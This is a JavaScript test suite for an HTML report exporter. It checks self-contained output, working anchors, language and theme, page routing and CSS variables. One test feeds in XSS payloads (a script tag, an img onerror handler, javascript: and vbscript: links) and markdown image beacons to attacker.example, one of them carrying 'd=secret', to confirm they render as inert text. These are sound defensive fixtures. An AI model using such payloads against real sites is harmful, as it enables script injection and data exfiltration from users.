import assert from "node:assert/strict";
import { readdirSync, readFileSync } from "node:fs";
import test from "node:test";

import { defaultRegistry } from "@quietwinners/core";

import "../dist/report/lib/allLocales.js";
import { REPORT_LANGUAGES } from "../dist/report/lib/langs.js";
import { questionTitle } from "../dist/report/lib/questions.js";
import {
  reportPageHref,
  reportPageOf,
  savedTeardownReport,
} from "../dist/report/savedTeardown.js";
import { DOCUMENT_SCRIPT_CSP_HASH, exportTeardownHtml } from "../dist/ssr.js";

const SHA = "0123456789abcdef".repeat(4);

const quote = (id, extra) => ({
  id,
  kind: "quote",
  quote: "Pro starts at $19 a month.",
  quote_lang: "en",
  source_name: null,
  url: `https://source-${id}.example/post`,
  title: `Source ${id}`,
  visibility: "public",
  published_at: null,
  observed_at: "2026-11-20",
  collected: false,
  ...extra,
});

const figure = (id, chapter, finished) => ({
  id,
  chapter,
  title: `Figure ${id}`,
  figure: { fig_id: id, title: `Figure ${id}`, ...finished },
});

const saved = (extra) => ({
  id: "td-1",
  site: "acme-tools.example",
  language: "en",
  created_at: "2026-11-20T08:00:00.000Z",
  coverage: {
    questionsTotal: 20,
    questionsAnswered: 19,
    handsOn: "included",
    missing: ["traffic.geo_device@quick"],
    expired: [],
  },
  one_pager: {
    headline: "Converter pages bring most visits.",
    intro: "Acme Tools converts recordings to text for journalists [e1].",
    how_it_grew: "Long-tail pages answer searches [e1].",
    what_it_earns: "The owner says $4,000 a month [e2].",
    build_your_own: "Two weeks for one person. The biggest risk is one search engine [e2].",
  },
  key_facts: {
    "traffic.visits": [
      {
        by: "you",
        value: { low: 40_000, high: null, unit: "visits_per_month" },
        status: "supported",
        claim_type: "estimated",
        as_of: "2026-11-20",
        evidence: ["e1"],
      },
    ],
  },
  scorecard: [{ question: "scores.growth", value: 4, status: "supported", evidence: ["e1"] }],
  chapters: [
    {
      key: "growth",
      title: "Growth",
      sections: [
        { heading: "Search", body: "Search leads [e1, e2].\n\n[fig:split]", takeaway: "Search [e2]." },
      ],
    },
    {
      key: "build",
      title: "Build",
      sections: [
        {
          heading: "Prompt",
          body: `\`\`\`\n${Array.from({ length: 30 }, (_, i) => `Step ${i + 1}`).join("\n")}\n\`\`\``,
        },
      ],
    },
  ],
  figures: [
    figure("split", "growth", {
      type: "bars",
      unit: "number",
      order: "given",
      items: [
        { label: "Search", value: 30, qualifier: "about", status: "estimated", source: ["e2"] },
        { label: "Direct", value: 10, qualifier: "about", status: "estimated", source: [] },
      ],
    }),
  ],
  data_blocks: {},
  evidence: [quote("e1"), quote("e2")],
  ...extra,
});

const attributes = (html, name) =>
  [...html.matchAll(new RegExp(`<[a-z][^>]*? ${name}="([^"]*)"`, "g"))].map(([, value]) => value);

test("an exported teardown is one document whose links all lead somewhere in it", () => {
  const html = exportTeardownHtml(saved(), { language: "en" });
  const ids = attributes(html, "id");
  assert.equal(new Set(ids).size, ids.length, "ids are unique");
  for (const page of ["cover", "growth", "build", "appendix"])
    assert.ok(ids.includes(`page-${page}`), page);
  const anchors = attributes(html, "href").filter((href) => href.startsWith("#"));
  assert.ok(anchors.length > 10);
  assert.deepEqual(
    anchors.filter((href) => !ids.includes(href.slice(1))),
    [],
  );
  assert.match(html, /Geography &amp; devices/, "what was not covered is said");
});

test("an exported teardown renders the Key moments timeline when present", () => {
  const html = exportTeardownHtml(
    saved({
      timeline: [
        { date: "2024-02-15", kind: "product", event: "Launched public converter.", refs: ["e1"] },
        { date: "2025-07", kind: "growth", event: "Search visits passed 40K.", refs: ["e2"] },
      ],
    }),
    { language: "en" },
  );
  assert.match(html, /class="rq-timeline"/);
  assert.match(html, /Launched public converter\./);
  assert.match(html, /Search visits passed 40K\./);
});

test("an exported teardown asks nobody for anything and runs one script of its own", () => {
  const html = exportTeardownHtml(saved(), { language: "en" });
  assert.deepEqual(attributes(html, "src"), []);
  assert.equal(/<link|@import|url\(/i.test(html), false);
  assert.equal(html.split("<script").length, 2);
  assert.ok(html.includes(`script-src ${DOCUMENT_SCRIPT_CSP_HASH};`));
  assert.ok(html.includes("default-src 'none'") && html.includes("img-src data:;"));
});

test("nothing in an exported teardown waits for a click, the starter prompt included", () => {
  const html = exportTeardownHtml(saved(), { language: "en" });
  for (let step = 1; step <= 30; step += 1) assert.ok(html.includes(`>Step ${step}<`), `step ${step}`);
  // The only buttons are the ones its script answers: theme, print, and copying the prompt
  const buttons = [...html.matchAll(/<button[^>]*>/g)].map(([tag]) => tag);
  assert.equal(buttons.length, 3);
  assert.ok(buttons.every((tag) => /data-qw-(?:theme-toggle|print-btn)|rq-prompt-copy/.test(tag)));
});

test("text saved with a teardown is shown as text", () => {
  const attack = '<script>alert(1)</script><img src=x onerror="alert(2)">';
  const html = exportTeardownHtml(
    saved({
      site: `evil.example"${attack}`,
      one_pager: { headline: attack, intro: `${attack} [e1]`, how_it_grew: `${attack} [e1]` },
      chapters: [
        {
          key: "growth",
          title: attack,
          sections: [
            {
              heading: attack,
              takeaway: attack,
              body: [
                attack,
                "![leak](https://attacker.example/pixel?d=secret)",
                "[a](javascript:alert(3)) [b](data:text/html,x) [c](vbscript:x) [ok](https://safe.example/)",
                "| a | b |\n| --- | --- |\n| ![leak](https://attacker.example/cell.gif) | x |",
              ].join("\n\n"),
            },
          ],
        },
      ],
      figures: [
        figure("split", "growth", {
          title: attack,
          type: "table",
          columns: ["", attack],
          rows: [[attack, attack]],
          row_sources: [["e1"]],
          source: ["e1"],
        }),
      ],
      evidence: [quote("e1", { title: attack, quote: attack, url: "javascript:alert(4)" })],
    }),
    { language: "en" },
  );
  assert.equal(html.split("<script").length, 2, "only its own script");
  const tags = html.replace(/"[^"]*"/g, '""');
  assert.equal(/<img|<iframe|<[^>]*\son[a-z]+\s*=/i.test(tags), false);
  assert.deepEqual(
    attributes(html, "href").filter((href) => !/^(?:#|https:\/\/)/.test(href)),
    [],
  );
  assert.deepEqual(
    attributes(html, "href").filter((href) => href.includes("attacker.example")),
    [],
  );
  assert.ok(attributes(html, "href").includes("https://safe.example/"));
});

test("saved images are left out where nothing serves them", () => {
  const asset = {
    id: SHA,
    sha256: SHA,
    path: "https://attacker.example/shot.png",
    content_type: "image/png",
    width: 1280,
    height: 720,
    url: "https://acme-tools.example/",
    step: 1,
    caption: "Home page",
    alt: "Home page",
    observed_at: "2026-11-20",
    scope: "",
  };
  const shot = figure("shot", "growth", { type: "screenshot", asset_id: SHA, source: ["e1"], asset });
  const html = exportTeardownHtml(saved({ figures: [shot] }), { language: "en" });
  assert.equal(/<img|attacker\.example/.test(html), false);
});

test("an exported teardown is worded in its language, light or dark on request", () => {
  for (const { code, ui_locale: tag } of REPORT_LANGUAGES)
    assert.ok(exportTeardownHtml(saved(), { language: code }).includes(`<html lang="${tag}">`), code);
  assert.match(exportTeardownHtml(saved(), { language: "en", theme: "dark" }), /<html lang="en" data-theme="dark">/);
});

test("pages are addressed with ?page=, and unknown ones open the overview", () => {
  const { report } = savedTeardownReport(saved(), "en");
  const at = (search) => reportPageOf(new URLSearchParams(search), report);
  assert.deepEqual(
    ["", "page=", "page=growth", "page=%20build%20", "page=appendix", "page=demand", "page=x"].map(at),
    ["cover", "cover", "growth", "build", "appendix", "cover", "cover"],
  );
  const query = new URLSearchParams("from=library&page=growth");
  assert.equal(reportPageHref("/t/1", query, "cover"), "/t/1?from=library");
  assert.equal(reportPageHref("/t/1", query, "build", "sec-1"), "/t/1?from=library&page=build#sec-1");
  assert.equal(reportPageHref("/t/1", new URLSearchParams(), "cover"), "/t/1");
  assert.equal(query.get("page"), "growth", "the current query is left alone");
});

test("every question of the registry has a name for readers in every language", () => {
  const questions = [...defaultRegistry().questions.keys()];
  assert.ok(questions.length > 100);
  for (const { code } of REPORT_LANGUAGES) {
    const unnamed = questions.filter((question) => !questionTitle(question, code)?.trim());
    assert.deepEqual(unnamed, [], code);
  }
  assert.equal(questionTitle("made.up", "en"), null);
  assert.equal(questionTitle("constructor", "en"), null);
});

test("standalone.css gives a value to everything the report styles read from their host", () => {
  const styles = new URL("../src/report/", import.meta.url);
  const read = (name) =>
    readFileSync(new URL(name, styles), "utf8").replace(/\/\*[\s\S]*?\*\//g, "");
  const rules = readdirSync(new URL("styles/", styles)).map((name) => read(`styles/${name}`));
  const code = ["../components/MarginCitations.tsx", ...readdirSync(styles)]
    .filter((name) => /\.tsx?$/.test(name))
    .map(read);
  const names = (text, pattern) => [...text.join("\n").matchAll(pattern)].map(([, name]) => name);
  const defined = new Set([
    ...names([...rules, read("standalone.css")], /[\s;{](--[a-z0-9-]+)\s*:/g),
    // Set on an element while the page runs
    ...names(code, /"(--[a-z0-9-]+)"/g),
  ]);
  // Without a fallback, and not completed at run time such as `var(--rq-cat-${index})`
  const needed = new Set(names([...rules, ...code], /var\((--[a-z0-9-]*[a-z0-9])\)/g));
  assert.ok(needed.size > 60);
  assert.deepEqual([...needed].filter((name) => !defined.has(name)), []);
});

/** Selectors of the rules of dist/report.css that hold `declaration`. */
function rulesWith(declaration) {
  const css = readFileSync(new URL("../dist/report.css", import.meta.url), "utf8").replace(/\/\*[\s\S]*?\*\//g, "");
  return [...css.matchAll(/([^{}]+)\{([^{}]*)\}/g)].flatMap(([, selector, body]) =>
    declaration.test(body) ? [selector.trim()] : [],
  );
}

test("the list of sources cuts a long quote short only where its number opens the rest", () => {
  // An exported or printed report opens nothing
  assert.deepEqual(rulesWith(/line-clamp:\s*\d/).filter((selector) => selector.includes(".rq-src-trail")), [
    ".rq-src-trail .rq-pop-quote:not(.rq-flat *)",
  ]);
});

test("a source keeps the line breaks of a post, and not those of another page", () => {
  const evidence = [
    quote("e1", { url: "https://x.com/acme/status/2135369220267610361", quote: "Acme update.\n\nMost people come back." }),
    quote("e2", { url: "https://acme-tools.example/pricing", quote: "$18\n\n$9 50% off\n\n/month" }),
  ];
  const html = exportTeardownHtml(saved({ evidence }), { language: "en" });
  const listed = [...html.matchAll(/<blockquote class="rq-pop-quote"([^>]*)>\u201c([^\n]*)/g)];
  assert.deepEqual(listed.map(([, attrs, line]) => [line, attrs.includes("data-post")]), [["Acme update.", true], ["$18", false]]);
  const kept = rulesWith(/white-space:\s*pre-line/).filter((selector) => selector.includes(".rq-pop-quote"));
  assert.ok(kept.length === 2 && kept.every((selector) => selector.endsWith(".rq-pop-quote[data-post]")), kept.join("\n"));
});
